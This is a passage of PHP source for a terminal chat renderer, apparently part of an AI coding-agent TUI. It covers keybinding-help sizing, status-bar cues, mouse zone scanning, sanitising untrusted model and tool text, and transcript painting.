     * {@see RenderFrame} for the same reason {@see $scanner} is: a wheel event
     * arrives *between* frames, so the only content height it can be clamped
     * against is the one already painted. {@see Chat} is immutable and would
     * discard a per-instance copy of it anyway.
     */
    public static function maxScrollOffset(): int
    {
        return self::publishedFrame()->maxScrollOffset();
    }

    /**
     * Content width the keybinding reference aims for, before its own border
     * and padding — see {@see renderKeyHelp()}. Chosen to hold the widest
     * declared row ({@see KeyBindingRegistry}'s key column plus its longest
     * description) without truncation on any terminal wide enough for it:
     * measured at 58 columns (a 14-column key field for `Ctrl+Shift+Tab`, one
     * space, and `Send, or accept the highlighted "/" command`).
     * `KeyHelpTest::testScrollingThroughItShowsEveryLiveBinding()` is what
     * keeps that headroom honest — it asserts every description is painted in
     * FULL, so a row grown past this width fails rather than being clipped.
     */
    private const KEY_HELP_COLS = 64;

    /**
     * The keybinding reference box's own chrome, in columns: 2 border columns
     * plus the 2 of `padding(0, 1)`. Taken off the terminal width before
     * {@see Style::width()} is given a content width, which the box then grows
     * past by exactly this much.
     *
     * NOT {@see SHELL_CHROME_COLS}, which CL-3 zeroed with the transcript
     * shell's border; this box (like the permission prompt, which shares its
     * `padding(1, 2)`) still paints its own. Two boxes, two paddings, two
     * numbers — sharing one would make the reference 2 columns
     * narrower than it can afford, and would break the moment either box's
     * padding changed.
     */
    private const KEY_HELP_CHROME_COLS = 4;

    /**
     * What the status bar says when the keybinding reference is open but the
     * window is too small to paint it ({@see keyHelpGeometry()} returns null).
     *
     * The whole bar, not an addition to it: the readouts it replaces are about
     * a chat the reference is currently swallowing every keystroke for, and the
     * bar is the one line that may not wrap.
     *
     * Fitted to the terminal like the bar itself (audit 15b-09): the widest of
     * {@see KEY_HELP_TOO_SMALL_FORMS} that fits is painted, and
     * {@see fitStatusBar()} cuts the last one on a terminal narrower than it.
     * This cue fires on any terminal under five rows, whatever its width, so
     * the shorter forms are reached.
     */
    private const KEY_HELP_TOO_SMALL = 'tui.key_help.too_small';

    /**
     * {@see KEY_HELP_TOO_SMALL} and its shorter forms, widest first. Each
     * shorter form leads with "? closes", the one thing a user who cannot see
     * the reference needs, so a cut keeps it.
     */
    private const KEY_HELP_TOO_SMALL_FORMS = [
        self::KEY_HELP_TOO_SMALL,
        'tui.key_help.too_small_2',
        'tui.key_help.too_small_3',
        'tui.key_help.closes',
    ];

    /**
     * What the status bar says when the keybinding reference is open OVER a
     * blocking permission prompt — the one overlay it outranks that is itself
     * waiting on the user.
     *
     * Same reasoning as {@see KEY_HELP_TOO_SMALL}, applied to the same hazard:
     * the reference wins both the slot and the keyboard (see
     * {@see renderView()}'s chain), so the prompt is invisible AND its `y`/`n`/
     * `a` do nothing while the turn stays `inFlight`. A modal that is invisible
     * and silent is a stuck terminal as far as the user can tell, so the bar
     * says the prompt is there and `?` is what gets to it.
     *
     * The whole bar, fitted to the terminal the same way (audit 15b-09): the
     * widest of {@see KEY_HELP_OVER_PROMPT_FORMS} that fits, then the cut. It
     * used to be held SHORTER than the in-flight bar it replaces (35 against
     * 36 columns) because the bar was never truncated; now every bar and both
     * cues are held to `$cols` directly, which
     * `KeyHelpTest::testTheCuesFitTheTerminalInEveryAppState()`
     * sweeps over app states and terminal sizes.
     *
     * Its width is a COLUMN count, not a byte count: `strlen` reads this cue
     * as 36 where `Width::of()` reads 35.
     *
     * Lang keys (audit 15b-14), like every form below: the forms are
     * resolved per frame ({@see translated()}) and fitted by display width,
     * so a translated cue still cannot overflow the row — {@see fitStatusBar()}
     * measures the rendered string.
     */
    private const KEY_HELP_OVER_PROMPT = 'tui.key_help.over_prompt';

    /** {@see KEY_HELP_OVER_PROMPT} and its shorter forms, widest first, as {@see KEY_HELP_TOO_SMALL_FORMS}. */
    private const KEY_HELP_OVER_PROMPT_FORMS = [
        self::KEY_HELP_OVER_PROMPT,
        'tui.key_help.over_prompt_2',
        'tui.key_help.over_prompt_3',
        'tui.key_help.closes',
    ];

    /**
     * The status bar's read-only marker ({@see readOnlyMarker()}), widest
     * first, each carrying its own trailing separator. The long form names
     * the way out, `/branch`, which is the one thing the read-only notice
     * says that the marker would otherwise lose once it scrolls away.
     */
    private const READ_ONLY_MARKER_FORMS = [
        'tui.status.read_only_long',
        'tui.status.read_only',
        'tui.status.read_only_short',
    ];

    /**
     * Lang keys resolved in order, for the form lists above.
     *
     * @param list<string> $keys
     * @return list<string>
     */
    private static function translated(array $keys): array
    {
        return array_map(static fn (string $key): string => Lang::t($key), $keys);
    }

    /**
     * The narrowest room the model segment ({@see modelIndicator()}) is
     * ellipsised into rather than dropped: five columns of an id and the
     * ellipsis. Narrower, the stub names no model anyone could recognise.
     */
    private const MODEL_SEGMENT_MIN_COLS = 6;

    /**
     * Upper clamp for {@see Chat::keyHelp()}, measured on the last rendered
     * reference. 0 when the whole list fits, or when it has never been drawn.
     *
     * How far the LAST rendered keybinding reference overflowed its box, in
     * lines. Carried between frames on {@see RenderFrame} for the same reason
     * maxScrollOffset is: the keystroke that scrolls arrives between frames,
     * so the only content height it can be clamped against is the one already
     * painted.
     *
     * Process-global and read by production code ({@see Chat::withKeyHelp()}
     * clamps against it), which is the shape of the three statics this
     * feature's review round had to add resets for — and it needs no reset
     * seam, for a reason that is a property rather than a habit:
     * {@see renderKeyHelp()} runs FIRST in {@see renderView()}'s overlay
     * chain, so it runs on every frame THIS renderer paints, and its two
     * early returns (reference closed, or box does not fit) both zero this
     * before returning ''. One such frame therefore clears it, which is
     * asserted rather than assumed, by
     * `KeyHelpTest::testTheOverflowCeilingResetsItselfOnAFrameWithoutTheReference()`.
     *
     * "Every frame this renderer paints" is the honest bound, not "every
     * frame": under the pane shell, `Pane::Agents` builds a bespoke frame
     * that never enters this chain (`Tui\Renderer::renderAgentDashboard()`),
     * so painted frames exist that leave the ceiling alone. The conclusion
     * survives on a second guarantee rather than on this one — nothing in
     * that pane can reach a `withKeyHelp()` call at all. Swept, rather than
     * argued: over the 95 printable runes x Ctrl on/off plus the nine named
     * keys x Ctrl on/off, `KeyboardHandler::claims()` in `Pane::Agents` lets
     * exactly SEVEN chords through to `Chat` — `Ctrl+A`, `Ctrl+C`, `Ctrl+O`,
     * `Ctrl+P`, `Ctrl+V`, `Ctrl+W`, `Ctrl+Tab` — and none of the seven is a
     * `withKeyHelp()` caller: they dispatch `/agents`, quit, toggle a tool's
     * output, open the palette, attach the clipboard image, delete a word and
     * cycle sessions. Both routes to the reference are claimed by the shell
     * there: `?` (unmodified, so rule 2 takes it) and `Enter`, without which
     * `submit()`'s `/keys` arm is unreachable too. And
     * {@see renderKeyHelp()} re-clamps `$start` against a freshly measured
     * ceiling regardless.
     *
     * A stale value can therefore only be READ between a frame that painted
     * the reference and a `withKeyHelp()` call with no frame in between.
     */
    public static function keyHelpMaxOffset(): int
    {
        return self::publishedFrame()->keyHelpMaxOffset();
    }

    /**
     * The reference box's `[contentWidth, boxRows]` for this terminal, or null
     * when it does not fit and must not be drawn at all.
     *
     * Neither bound has a floor, and that is deliberate in both directions:
     *
     * - width: {@see Style::width()} sets the CONTENT width and the box grows
     *   past it by {@see KEY_HELP_CHROME_COLS}. A floor would produce a
     *   five-column box on a four-column terminal, and one column over is
     *   still an over-wide frame line — the absolute-cursorTo row collision
     *   {@see renderView()}'s tail clip exists to prevent.
     * - height: the box may never be taller than `rows - 2`. Veil composites
     *   the overlay without truncating the row underneath, and the status bar
     *   on the last row is deliberately not width-truncated
     *   ({@see renderStatusBar()}) — so a box that reached that row would cover
     *   its first `$width` columns and leave the rest of the bar hanging past
     *   the box's right edge. A floor that let the box grow into those rows on
     *   a very short terminal is exactly what once made that happen.
     *
     * So a terminal under 5 columns or under 5 rows gets no box. Read by
     * {@see renderKeyHelp()} to size it and by {@see renderStatusBar()} to
     * decide whether the reference needs announcing in words instead.
     *
     * @return array{0: int, 1: int}|null
     */
    private static function keyHelpGeometry(Chat $chat): ?array
    {
        $width = min(self::KEY_HELP_COLS, $chat->cols() - self::KEY_HELP_CHROME_COLS);
        $boxRows = $chat->rows() - 2;

        return $width < 1 || $boxRows < 3 ? null : [$width, $boxRows];
    }

    /**
     * The zone-scan pass, run exactly ONCE per frame and only at the root.
     *
     * sugar-mouse (like bubblezone) records absolute bounding boxes as it
     * walks the string, so scanning a sub-widget's output would register
     * boxes relative to that widget's own origin rather than the terminal's
     * — every nested scan would have to be thrown away and redone here
     * anyway. Scanning after the last compositing step (including the
     * palette overlay) is therefore both the cheapest and the only correct
     * placement.
     *
     * "Root" is this renderer's own frame, which is the terminal's root only
     * while `Chat` runs standalone. When the pane shell hosts it the frame is
     * a sub-frame, and re-scanning the composed shell frame instead is not an
     * option: the markers are ~29 Private-Use cells that
     * `Style::render()`/`Layout::joinHorizontal()`/{@see
     * \SugarCraft\Code\Tui\Renderer} would all measure as content, breaking
     * the pane box the same way marking a tool row in place breaks it (see
     * {@see $toolCallZones}). So the scan stays here and the shell declares
     * the sub-frame's terminal position through {@see setZoneOrigin()}, which
     * {@see Chat::zoneAt()} subtracts before hit-testing. The origin is reset
     * here, on every frame, so the standalone path is always `[0, 0]`.
     *
     * The scan is skipped outright when `CANDY_CODE_DISABLE_MOUSE` is set —
     * with tracking off no mouse coordinates ever arrive, so keeping a stale
     * zone registry around would be pure waste. Sentinel *stripping* is
     * unconditional: the markers are Private-Use codepoints a terminal would
     * paint as a replacement glyph, and sugar-core's line diff counts them
     * as content.
     *
     * Marker-free frames take a `str_contains()` fast path (~0.0004ms) and
     * skip both the parse and the strip. That is not a micro-optimisation:
     * {@see \SugarCraft\Mouse\Scan::parse()} walks the frame cluster by
     * cluster through `grapheme_extract()`, which measures ~24ms on a
     * full-screen frame — roughly doubling the cost of a keystroke repaint.
     * {@see markSessionTab()} is currently the only caller of
     * {@see \SugarCraft\Mouse\Mark::zone()}, and it only fires when the
     * session tab strip is drawn at all (≥2 sessions on disk), so a
     * single-session run still takes this branch on every frame.
     *
     * The scan is also non-fatal. Of sugar-mouse's malformed-markup matrix
     * (the {@see \SugarCraft\Mouse\Scan} class docblock) only a DUPLICATE id
     * throws — an orphan close or an unclosed open is skipped and registers
     * no zone, and a lone sentinel's own 3 bytes are skipped as zero cells
     * while the text after it is measured as ordinary text — and this runs inside
     * `Chat::view()`, where an escaping exception kills the whole TUI.
     * Degrading to "no zones this frame" costs at most an unclickable frame;
     * the alternative is a crash. Untrusted text is sentinel-stripped on the
     * way in (see {@see untrusted()}), so a throw here means OUR markup is
     * wrong, not that a model injected something.
     *
     * @param string $frame The fully-composited root frame.
     * @param int    $width Viewport width; zone end columns clamp to it.
     */
    public static function scanRoot(string $frame, int $width, ?RenderFrame $render = null): string
    {
        // Every recorded box below is relative to THIS frame; a host that
        // composes it elsewhere re-declares the offset after compositing.
        $render = $render ?? self::publishedFrame();
        $render->resetZoneOrigin();

        if (!str_contains($frame, Sentinel::OPEN) && !str_contains($frame, Sentinel::CLOSE)) {
            self::scanner()->clear();

            return $frame;
        }

        if (Chat::mouseMode() === MouseMode::Off) {
            self::scanner()->clear();
        } else {
            try {
                self::scanner()->scan(self::maskImageMarkers($frame), $width);
            } catch (\Throwable) {
                self::scanner()->clear();
            }
        }

        return self::stripZoneMarkers($frame);
    }

    /**
     * Blank every Private-Use cell that is NOT part of a well-formed zone
     * sentinel, for the scan copy only.
     *
     * Historically the image overlay and the zone marker landed on the same
     * codepoints — `ImageOverlay::MARKER_BASE` was U+E000 and a marker cell was
     * `MARKER_BASE + id`, so the first picture {@see renderToolImage()} placed
     * in a frame emitted a byte-identical copy of {@see Sentinel::OPEN} and the
     * second emitted {@see Sentinel::CLOSE}. Handed to the scanner verbatim,
     * those stray sentinels parsed as zone markup: measured, one image marker
     * sitting between two marked regions made the scan drop every zone after
     * it — session tabs, tool rows, and the status bar's `pane:menu` all
     * stopped responding to clicks the moment a screenshot was on screen.
     * The allocator has since moved to U+E002 + id (a32c4faae ruling,
     * follow-up 2 of 2), so live image markers can no longer speak the zone
     * language. The mask stays as defense-in-depth: any other PUA codepoint
     * that reaches a frame — a Nerd Font glyph in model output, a marker from
     * a pre-move recording — is blanked to an equal-width space instead of
     * being handed to the scanner to interpret.
     *
     * Only the string the scanner reads is masked; the frame that goes to the
     * terminal keeps its real markers, because `Program` still has to resolve
     * them into paints. A marker's cell is a single width-1 codepoint and is
     * replaced by a single space (its zero-width authenticating escape is an
     * OSC, which the scanner already skips), so every zone's column arithmetic
     * is unchanged — which is the whole reason this is a mask rather than a
     * strip.
     *
     * The frame the terminal receives does not need the same treatment. A bare
     * Private-Use codepoint there is just a glyph: since audit 15b-17
     * `ImageOverlay::resolve()` paints only a cell preceded by the escape
     * `ImageOverlay::marker()` emits — which {@see untrusted()} and SugarMarkdown
     * both strip from model and tool text — and leaves every other cell in the
     * block, Powerline and Nerd Font icons included, as it found it.
     *
     * Sentinel triples are matched first in the alternation so genuine markup
     * survives; anything else in the PUA block (an image marker, or a Nerd
     * Font glyph in model output) becomes a space. A frame carrying invalid
     * UTF-8 makes the `/u` match fail, and the unmasked frame is scanned
     * instead — the pre-existing behaviour, and the caller already treats a
     * throw from the scan as "no zones this frame".
     */
    private static function maskImageMarkers(string $frame): string
    {
        $masked = preg_replace_callback(
            '/(\x{E000}\/?[A-Za-z0-9._:-]*\x{E001})|[\x{E000}-\x{F8FF}]/u',
            static fn(array $m): string => ($m[1] ?? '') !== '' ? $m[1] : ' ',
            $frame,
        );

        return $masked ?? $frame;
    }

    /**
     * The canonical marked-frame policy — {@see Sanitize::untrustedForMarkedFrames()}
     * — for every string that originated outside this process (model replies,
     * tool output, pasted keystrokes).
     *
     * The sentinel strip is the security half. `Sanitize::untrusted()` alone
     * removes only ANSI/C0/C1/DEL; `U+E000`/`U+E001` are well-formed 3-byte
     * UTF-8 Private-Use codepoints, so they survive it untouched and would
     * reach {@see scanRoot()}'s parser verbatim. A model reply — or any tool
     * output echoed into a message: a file read, a web fetch, a shell command
     * run in a hostile repo — could then either crash the render (duplicate
     * ids make `Scan::parse()` throw) or, worse, register attacker-chosen
     * boxes in the hit-test registry {@see Chat::zoneAt()} reads, hijacking
     * clicks meant for real UI. Stripping at the boundary keeps the invariant
     * that only {@see \SugarCraft\Mouse\Mark}-emitted markers ever reach the
     * scan. sugar-core composes the two sweeps so the predicate lives in one
     * audited place rather than re-rolled per application.
     *
     * Carriage returns are mapped to line feeds on top
     * ({@see Sanitize::untrustedForDisplay()}, audit 15b-07). The marked-frame
     * policy keeps CR by contract, but on the wire CR is a cursor motion: it
     * returns to column 0 of the current physical row, so the rest of a user
     * or system row, a tool name, or an expanded Bash result with a progress
     * bar overwrote the Files pane and the borders to its left while the frame
     * string still looked like one row to the diff renderer. Mapping, not
     * dropping, keeps every byte of the text on screen and agrees with
     * {@see collapseToolOutput()}'s own `\r\n|\r|\n` split.
     *
     * What is deliberately NOT stripped: the rest of the Private-Use block.
     * Image markers no longer live in the text alone — a marker is an escape
     * plus its U+E002 + id cell, and the escape half cannot survive the ANSI
     * sweep — so a model reply carrying U+E002 cannot paint a copy of an
     * on-screen picture, and Powerline / Nerd Font glyphs in tool output
     * (`eza --icons`, a starship prompt) stay visible (audit 15b-17).
     *
     * The consequence every caller has to respect: the result may now carry an
     * LF where the input had a CR, so a value painted into a ONE-line row (a
     * tool head, a placeholder, a hint) must be folded through
     * {@see oneLine()} rather than this alone. The mapping is 1:1 per
     * character except CRLF → LF, so the input box's two-pass caret math
     * ({@see renderInput()}) still lands on the same visible column.
     */
    private static function untrusted(string $text): string
    {
        return Sanitize::stripZoneSentinels(Sanitize::untrustedForDisplay($text));
    }

    /**
     * {@see untrusted()} folded to a single row: every run of control or
     * whitespace characters (the LF a CR was just mapped to included) becomes
     * one space, via {@see PaneLabel::of()} — the same fold the sidebars and
     * the "/" popup apply.
     *
     * For values painted into a row that must stay ONE terminal line: a tool
     * head is a click zone located by `str_contains()` on its recorded head
     * ({@see $toolRowHeads}), so a break inside it would split the zone across
     * two rows and leave the recorded label matching nothing. Applied BEFORE
     * `Width::truncate()`, which is a width tool and keeps LF.
     */
    private static function oneLine(string $text): string
    {
        return PaneLabel::of(self::untrusted($text));
    }

    /**
     * Remove every `U+E000 <id> U+E001` open/close sentinel pair emitted by
     * {@see \SugarCraft\Mouse\Mark}. Matched byte-wise against Mark's own id
     * charset (plus the closing `/`) so a frame carrying invalid UTF-8 can
     * never make the pattern fail open and leak markers to the terminal.
     */
    private static function stripZoneMarkers(string $frame): string
    {
        return (string) preg_replace(self::ZONE_MARKER_PATTERN, '', $frame);
    }

    /**
     * The frame's text bytes only, discarding any pixel-graphics image layer
     * {@see renderView()} collected.
     *
     * Kept as the entry point for every caller that only wants the literal
     * frame (tests, and anything composing the frame into something else):
     * an image layer is meaningless without a {@see \SugarCraft\Core\Program}
     * to paint it, and a plain string is what sugar-core's `Model::view()`
     * contract calls the simple case.
     */
    public static function render(Chat $chat): string
    {
        return self::renderView($chat)->body;
    }

    /**
     * The full frame plus the pixel-graphics layer for any image-bearing tool
     * result in the transcript (§9 E3).
     *
     * Sixel/Kitty/iTerm2 blobs are not text and cannot be diffed by
     * sugar-core's line renderer, so — exactly as `sugar-gallery`'s
     * `PosterCard` does — each blob is registered with a per-frame
     * {@see ImageLayer}, which hands back a marker block to sit in the text
     * frame, and the collected {@see ImageLayer::placements()} ride out on the
     * {@see View}. `Program::renderFrame()` resolves those markers to screen
     * positions and paints the blobs on top of the text frame, so nothing
     * beyond returning them is needed here. A fresh layer per call is required:
     * ids are positional to THIS frame, and a reused layer would keep painting
     * images whose markers have since scrolled out of the transcript.
     *
     * $agentStripFocus is the run the live agents strip holds the keyboard on
     * (roadmap P-B3), which is the hosting shell's state
     * ({@see \SugarCraft\Code\App\App::$agentStripFocus}); null paints the
     * strip unfocused. $agentStripDismissed are the runs the user took off it
     * ({@see \SugarCraft\Code\App\App::$agentStripDismissed}).
     *
     * @param array<string, true> $agentStripDismissed
     */
    public static function renderView(Chat $chat, ?string $agentStripFocus = null, array $agentStripDismissed = []): View
    {
        if (!self::$transcriptWindowCheck || !self::$transcriptWindow) {
            return self::paintView($chat, $agentStripFocus, $agentStripDismissed, self::$transcriptWindow);
        }

        // The guard: the whole render first, then the windowed one, which is
        // the frame that stays published. Everything a frame hands on is
        // compared: the bytes, the picture layer, the click zones, the
        // frame's head and zone registries, the scroll ceiling and the
        // selectable text. A frame reads the clock (a live run's elapsed
        // seconds), so the two paints can straddle a tick: a difference
        // counts only when the pair painted again still shows it.
        for ($attempt = 1; ; $attempt++) {
            $whole = self::paintView($chat, $agentStripFocus, $agentStripDismissed, false);
            $wholeFrame = self::publishedFrame();
            $wholeZones = self::scanner()->all();
            $windowed = self::paintView($chat, $agentStripFocus, $agentStripDismissed, true);
            $frame = self::publishedFrame();
            $differs = match (true) {
                $whole->body !== $windowed->body => 'body',
                $whole->images != $windowed->images => 'images',
                $wholeZones != self::scanner()->all() => 'zones',
                $wholeFrame->toolRowHeads() !== $frame->toolRowHeads() => 'toolRowHeads',
                $wholeFrame->toolCallZones() !== $frame->toolCallZones() => 'toolCallZones',
                $wholeFrame->agentLineZones() !== $frame->agentLineZones() => 'agentLineZones',
                $wholeFrame->maxScrollOffset() !== $frame->maxScrollOffset() => 'maxScrollOffset',
                $wholeFrame->selectableRegion() !== $frame->selectableRegion() => 'selectableRegion',
                $wholeFrame->selectableLines() !== $frame->selectableLines() => 'selectableLines',
                default => null,
            };
            if ($differs === null) {
                break;
            }
            if ($attempt === 3) {
                throw new \LogicException("the windowed transcript frame differs from the whole render: {$differs}");
            }
        }

        return $windowed;
    }

    /**
     * {@see renderView()}'s paint, with the transcript windowed ({@see
     * $transcriptWindow}) or whole.
     *
     * @param array<string, true> $agentStripDismissed
     */
    private static function paintView(Chat $chat, ?string $agentStripFocus, array $agentStripDismissed, bool $window): View
    {
        $theme = $chat->theme();
        $images = new ImageLayer();
        // Both per-frame registries start empty on a fresh frame:
        // their entries are positional to the frame being built, so a leftover
        // row from the previous frame would be marked at the wrong place (or
        // registered twice, which makes the zone scan throw). The layout heads
        // are reborn with them but kept a SEPARATE registry - see
        // RenderFrame::$toolRowHeads for why the layout question and the click
        // question are answered from two registries rather than one. The four
        // compositor inputs carry across (App::view armed them before this
        // paint); the Ctrl+O key is re-noted from the chat, the one registry
        // value that is chat state rather than frame geometry.
        $drawing = self::publishedFrame()->beginNext();
        $drawing->noteCtrlOThoughtKey($chat->latestThoughtKey());
        // One number, named once. Every producer that writes into $blocks below
        // is held to it, and fitToPane() is the backstop for the ones whose
        // own layout rules say otherwise (code blocks, tables, CJK runs).
        //
        // Floored at 1, not 20 (audit 15b-09). A floor of 20 made the shell 26
        // cells wide on any terminal under 26 columns, and every overlay
        // composited onto that backdrop was 26 wide too, so on the standalone
        // path the terminal soft-wrapped every row. The floor used to be
        // load-bearing because renderToolImage() reserved at least 8 cells for
        // a picture; it now reserves `max(1, min(IMAGE_COLS, $width))`, so the
        // marker block can never be wider than the pane it sits in and
        // fitToPane() never rewrites the reserved cells. CL-3 removed the
        // bordered shell, so SHELL_CHROME_COLS is 0 and the transcript gets
        // the full width; the floor keeps its meaning for a cols=0 degenerate
        // size, and clipFrameToCols() still cuts the frame down at the narrow
        // sizes where the boxes that DID keep chrome (input, slash popup)
        // cannot fit.
        $contentWidth = max(1, $chat->cols() - self::SHELL_CHROME_COLS);
        // Roadmap P-C2: with the shell's Agent View open, the transcript area
        // is that run's own transcript — its projected rows, drawn by the same
        // renderer, so tool rows expand, thoughts fold and diffs are gutted
        // exactly as in the parent's. The parent's in-flight extras below (its
        // live thought, its streaming reply) are the parent's, and stay out.
        $openView = $drawing->agentView();
        // The windowed transcript ({@see windowTranscript()}) serves the
        // parent's settled blocks from the block cache. An Agent View's rows
        // are projected afresh each frame, so no record would ever match.
        $cache = $window && $openView === null ? (self::$blockCache ??= new TranscriptBlockCache()) : null;
        self::$windowStats = ['rendered' => 0, 'served' => 0, 'blocks' => 0, 'skippedLines' => 0, 'windowLines' => 0, 'visited' => 0, 'reused' => 0, 'refitted' => 0, 'scannedRows' => 0];
        $zoneMarks = null;
        $draft = null;
        $blocks = self::renderHistory(
            $openView === null ? $chat->history : $openView['rows'],
            $theme,
            $contentWidth,
            $chat->expanded(),
            $images,
            $chat->mosaic(),
            // Row budget for a single picture: anything taller is clipped off
            // the frame's tail anyway, so encoding it would be pure waste.
            // CL-3: the shell's 2 border rows are gone with the border, so
            // the terminal's full height is budget.
            max(1, $chat->rows()),
            // Roadmap P-B2: the delegated runs' live state, for the line
            // under each Task row. Read here, never advanced: its clock moves
            // in update() (Chat's pump tick), so this frame stays a pure
            // function of state.
            $chat->agentLive(),
            // Roadmap 3.B-3: the session's ledger as its runner holds it (a
            // memory read), so a pruned or distilled tool row wears its
            // badge — live, as a turn's `Prune` lands. An open Agent View
            // shows another run's rows, which this ledger does not describe.
            $openView === null ? $chat->contextLedgerView() : null,
            // VIS-1: the parent chat, for the empty-history startup summary;
            // an Agent View's transcript belongs to the delegated run, not to
            // this launch, so it passes null and keeps the placeholder.
            $openView === null ? $chat : null,
            $drawing,
            $cache,
            $zoneMarks,
            $draft,
        );
        // Only the settled transcript is worth memoizing once fitted; the
        // live blocks appended below change from one frame to the next.
        $settledBlocks = self::noBlocks($blocks) ? 0 : \count($blocks);
        self::$windowStats['blocks'] = $settledBlocks;
        $layout = $cache?->layout();
        if ($layout !== null && ($draft === null || $settledBlocks !== \count($blocks))) {
            // An empty transcript (the startup summary, one empty block):
            // nothing to lay out, and the next frame walks every block.
            $draft = null;
            $layout->invalidate();
        }
        if ($openView !== null) {
            if (self::noBlocks($blocks) && $openView['attach'] === null) {
                $blocks = [self::dim($theme)->render(
                    $openView['transcript'] || $openView['state']?->isFinished() === false
                        ? Lang::t(\SugarCraft\Code\Tui\AgentViewHeader::WAITING)
                        : Lang::t(\SugarCraft\Code\Tui\AgentViewHeader::NO_TRANSCRIPT),
                )];
            }
            // P-E2: a question this run is waiting on shows in its own view
            // as well as in the modal over it, so the view says why the run
            // stopped moving. Every byte of the call stays visible text, as
            // in the modal (audit 15b-19).
            $request = $chat->pendingPermission();
            $ask = $request?->pendingAsk;
            $asker = $ask === null ? null : \SugarCraft\Code\Permissions\AskOrigin::locate($ask, $chat->history, $chat->agentLive());
            if ($request !== null && $asker !== null && $asker->id === $openView['id']) {
                $waiting = Style::new()->foreground($theme->userLabel)->bold()->render('⏳ ' . Lang::t('tui.agent_view.waiting_on_you') . ' ')
                    . Style::new()->foreground($theme->systemLabel)->render(
                        Lang::t('tui.agent_view.answer_in_prompt', ['call' => self::permissionVisibleOneLine(Message::describeToolCall($request->toolCall))]),
                    );
                $blocks = self::withBlock($blocks, $waiting);
            }
        } elseif ($chat->inFlight) {
            // E494 - the model's THINKING while the turn runs, painted above
            // the reply and below whatever has already settled.
            //
            // Two states, split on whether the model has started SPEAKING:
            //  - still thinking (no reply text yet): the trace itself, newlines
            //    kept, as a rolling tail sized to the viewport - the user
            //    reads the thought as it is written;
            //  - past the thought (the reply is streaming): it folds into the
            //    same collapsible "💭 Thought" row a settled turn gets, so the
            //    answer is not pushed off-screen by the reasoning behind it.
            //    A click opens it, keyed THOUGHT_LIVE_KEY until it lands.
            //
            // ABOVE the partial, not below it: the model thinks and then
            // speaks, so a thought under the prose it produced would invert
            // the causality the transcript is meant to show.
            $liveThought = $chat->reasoningText();
            if (trim($liveThought) !== '') {
                $thought = $chat->streamingText() === ''
                    ? self::renderLiveThinking($liveThought, $theme, $contentWidth, max(3, $chat->rows() - self::THINKING_LIVE_CHROME_ROWS))
                    : self::renderThought($liveThought, $theme, $chat->expanded(), self::THOUGHT_LIVE_KEY, $drawing);
                $blocks = self::withBlock($blocks, $thought);
            }
            // The reply so far, when the model has started writing one
            // (Phase 0 item 13). It sits ABOVE the spinner
            // rather than replacing it: the turn is still running - more text
            // is coming, and possibly tool calls after it - so removing the
            // only "still working" affordance the moment the first token
            // landed would make a mid-stream pause look like a finished
            // answer.
            //
            // Rendered here rather than pushed into $chat->history because a
            // half-written reply is not a turn: see Chat::$streamingText for
            // why it must not be checkpointed, compacted or re-sent.
            $partial = $chat->streamingText();
            if ($partial !== '') {
                $stream = self::renderStreamingTurn($partial, $theme, $contentWidth);
                $blocks = self::withBlock($blocks, $stream);
            }
            // Visible in the chat window itself, not just the status bar -
            // a spinner-only status line is easy to miss; this sits right
            // where the reply is about to appear.
            $thinking = Style::new()->foreground($theme->assistantLabel)->render(self::thinkingLine($chat));
            $blocks = self::withBlock($blocks, $thinking);
        }
        // Everything above wrote into $blocks; this is the single choke point
        // where the pane-width invariant is enforced over all of it.
        $changedPiece = 0;
        if ($cache === null) {
            $pieces = [self::fitToPane($blocks, $contentWidth, $drawing, $settledBlocks)];
            $pieceLines = [substr_count($pieces[0], "\n") + 1];
        } elseif ($draft === null || $layout === null) {
            [$pieces, $pieceLines] = self::fitPieces($blocks, $contentWidth, $drawing, $settledBlocks);
        } else {
            [$pieces, $pieceLines, $changedPiece] = self::fitLayout($blocks, $contentWidth, $drawing, $settledBlocks, $layout, $draft);
        }
        // The transcript window: the rows above it are counted, never joined
        // or scanned. It starts at a block, far enough up to fill the
        // viewport at this scroll offset with a viewport to spare; the slice
        // below checks that it did, and falls back to the whole body if not.
        $skipped = 0;
        $firstPiece = 0;
        if ($draft !== null && $zoneMarks !== null && \count($zoneMarks) === $settledBlocks && $settledBlocks > 1) {
            [$firstPiece, $skipped] = self::transcriptWindow($pieceLines, $settledBlocks, 2 * $chat->rows() + max(0, $chat->scrollOffset()));
        }
        $bodyLines = array_sum($pieceLines);
        $bodyFirstLine = $pieces === [] ? '' : explode("\n", $pieces[0], 2)[0];
        $body = implode("\n", $firstPiece === 0 ? $pieces : \array_slice($pieces, $firstPiece));
        $input = self::renderInput($chat, $theme, $drawing);
        $rows = $chat->rows();
        // ISS-046: the "/" popup used to paint every match — `filter('')` is
        // all 48 commands — and {@see render()}'s tail clip then slid the
        // input box and the selected row off the top of the frame. The popup
        // is therefore rendered BELOW, once every block that shares the frame
        // with it knows its own height; $slashMenu keeps its slot here so the
        // assembly order below stays exactly as it was.
        $agentHeaderUp = $openView !== null && $rows >= 4;

        // CL-3: the transcript shell paints BARE. Its rounded border +
        // padding(1, 2) (6 cols, 4 rows) is removed unconditionally — the
        // hosted App already frames this frame in its own ChatPane box, and
        // the two frames together were the double chat frame the user
        // ruling kills. Upstream crush renders borderless too, so the
        // standalone path stays consistent; SHELL_CHROME_COLS documents the
        // now-zero chrome every width derivation below still reads through.
        // The click zones: with a layout, the rows a search over the whole
        // body claims, found without reading the unchanged rows above the
        // window again (searchTranscriptZones()); otherwise the body is the
        // whole body and is searched as it stands.
        $zoned = $draft !== null && $layout !== null;
        if ($zoned) {
            $reuse = $draft['reuse'];
            self::searchTranscriptZones(
                $layout,
                $drawing,
                $pieces,
                $pieceLines,
                $bodyLines,
                $reuse === 0 ? 0 : $layout->zoneMarks[$reuse][0],
                $reuse === 0 ? 0 : $layout->zoneMarks[$reuse][1],
                array_sum(\array_slice($pieceLines, 0, $changedPiece)),
            );
        }

        $shell = $zoned
            ? self::applyZoneClaims($body, $skipped, $layout, $drawing)
            : self::markAgentLines(self::markToolCalls($body, $drawing), $drawing);
        // P-C2: a worker the view opened that keeps no transcript of its own
        // (a workflow stage, a background session) is its live output buffer,
        // in AgentOutputPane's Attach mode — the full-focus pane the dashboard
        // names "attach", drawn where the transcript was.
        if ($openView !== null && $openView['attach'] !== null) {
            $shell = self::clipRowsToCols(
                \SugarCraft\Code\Tui\AgentOutputPane::render(
                    $openView['attach'],
                    max(1, $chat->cols() - 2),
                    max(4, $chat->rows() - 6),
                    $theme,
                    \SugarCraft\Code\Tui\Mode::Attach,
                ),
                $chat->cols(),
            );
        }

